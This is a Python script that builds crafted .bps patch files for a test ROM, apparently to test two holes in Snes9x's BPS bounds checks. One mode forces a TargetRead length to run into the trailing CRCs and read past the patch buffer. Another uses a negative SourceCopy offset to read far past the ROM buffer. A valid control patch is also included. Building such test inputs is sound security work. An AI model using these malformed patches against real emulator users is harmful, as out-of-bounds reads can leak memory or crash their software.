#!/usr/bin/env python3
"""Builds a broken .bps patch for a test ROM (2.13: upstream Snes9x's bps bounds checks and the two holes left in them).

    make_bad_bps.py rom.sfc out.bps targetread|sourcecopy|good

The patch's own CRC and the ROM's CRC are right, so Snes9x reads its commands; what is wrong is inside them.
targetread: the last command's length runs on into the CRCs at the end of the patch (its first byte has no end bit;
  the CRCs' bytes end it), so the read position is past size - 12 when the TargetRead copy starts: size - 12 - addr wraps round and a
  length of tens of thousands of bytes reads past the patch. A free byte of the ROM ($7000) and the target CRC (not
  checked before the commands run) are picked so the decoded length fits the target but not the patch; the ROM is
  written back with its header checksum made right again.
sourcecopy: a SourceCopy whose offset takes the source position 16 bytes below 0: rom_size - position wraps round, and
  the copy reads 4 GB past the ROM's buffer.
good: a patch that changes the byte at $7001 to $5A (the target CRC right): Snes9x applies it.
"""
import struct
import sys
import zlib

rom_path, out_path, kind = sys.argv[1], sys.argv[2], sys.argv[3]
rom = bytearray(open(rom_path, "rb").read())


def enc(n):  # beat's number encoding (XPSdecode reads it)
    out = bytearray()
    while True:
        x = n & 0x7F
        n >>= 7
        if n == 0:
            out.append(0x80 | x)
            return bytes(out)
        out.append(x)
        n -= 1


def xps(data, addr):  # memmap.cpp's XPSdecode, in uint32
    offset, shift = 0, 1
    while addr < len(data):
        x = data[addr]
        addr += 1
        offset = (offset + (x & 0x7F) * shift) & 0xFFFFFFFF
        if x & 0x80:
            break
        shift = (shift << 7) & 0xFFFFFFFF
        offset = (offset + shift) & 0xFFFFFFFF
    return offset, addr


def fix_checksum(r):
    struct.pack_into("<HH", r, 0x7FDC, 0xFFFF, 0x0000)
    c = sum(r) & 0xFFFF
    struct.pack_into("<HH", r, 0x7FDC, c ^ 0xFFFF, c)


def patch(body, target_size, target_crc):
    head = b"BPS1" + enc(len(rom)) + enc(target_size) + enc(0)
    p = head + body + struct.pack("<II", zlib.crc32(rom), target_crc)
    return p + struct.pack("<I", zlib.crc32(p))


if kind == "sourcecopy":
    # SourceCopy (mode 2) of 64 bytes, offset -16 (negative: low bit 1)
    data = patch(enc(((64 - 1) << 2) | 2) + enc((16 << 1) | 1), len(rom), 0)
elif kind == "good":
    target = bytearray(rom)
    target[0x7001] = 0x5A
    # SourceRead $7001 bytes, TargetRead 1 byte ($5A), SourceRead the rest
    body = enc(((0x7001 - 1) << 2) | 0) + enc((0 << 2) | 1) + b"\x5a" + enc(((len(rom) - 0x7002 - 1) << 2) | 0)
    data = patch(body, len(rom), zlib.crc32(target))
elif kind == "targetread":
    target_size = 0x400000
    found = None
    for v in range(256):
        rom[0x7000] = v
        fix_checksum(rom)
        src = struct.pack("<I", zlib.crc32(rom))
        if src[0] & 0x80:
            continue  # the length must run on past the ROM's CRC's first byte (else it is too short)
        for t0 in range(0x80, 0x100):  # where the length ends if the ROM's CRC doesn't end it
            tcrc = bytes([t0, 0, 0, 0])
            # the last command's first byte: TargetRead (low bits 1), no end bit; the CRCs follow it
            tail = bytes([0x01]) + src + tcrc
            length_code, end = xps(tail, 0)
            if length_code & 3 != 1:
                continue
            length = (length_code >> 2) + 1
            if 20000 <= length <= target_size:
                found = (v, t0, length)
                break
        if found:
            break
    assert found, "no free byte gives a usable length"
    v, t0, length = found
    data = patch(bytes([0x01]), target_size, t0)
    size, addr = len(data), len(data) - 13
    code, addr = xps(data, addr)
    assert code & 3 == 1 and addr > size - 12 and (code >> 2) + 1 == length, (code, addr, size)
    open(rom_path, "wb").write(rom)
else:
    sys.exit("kind: targetread, sourcecopy or good")
open(out_path, "wb").write(data)
print(f"wrote {out_path} ({kind}, {len(data)} bytes)")
